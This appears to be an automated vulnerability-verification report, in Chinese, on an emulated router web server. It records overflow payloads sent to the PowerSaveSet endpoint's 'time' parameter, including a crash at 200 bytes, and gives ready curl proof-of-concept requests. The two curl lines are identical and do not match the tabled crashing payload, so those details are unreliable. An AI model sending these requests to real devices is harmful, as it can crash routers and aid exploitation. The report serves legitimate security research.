# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 1 · `setSmartPowerManagement` → sprintf[bof]

- 结论：**动态崩溃**
- 源：websGetVar(time) · via `v13` · 端点 `PowerSaveSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `time` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `time` = `A:BBBBBBBBBBBB…（200B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/PowerSaveSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "time=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA%3AB%3AC%3AD"
```

## 链 2 · `setSmartPowerManagement` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(time) · via `v14` · 端点 `PowerSaveSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `time` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `time` = `A:BBBBBBBBBBBB…（200B）` | 未崩溃 |  |
| `time` = `A:B:CCCCCCCCCC…（512B）` | 未崩溃 |  |
| `time` = `A:B:C:DDDDDDDD…（1024B）` | 未崩溃 |  |
| `time` = `EEEEEEEEEEEEEE…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/PowerSaveSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "time=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA%3AB%3AC%3AD"
```

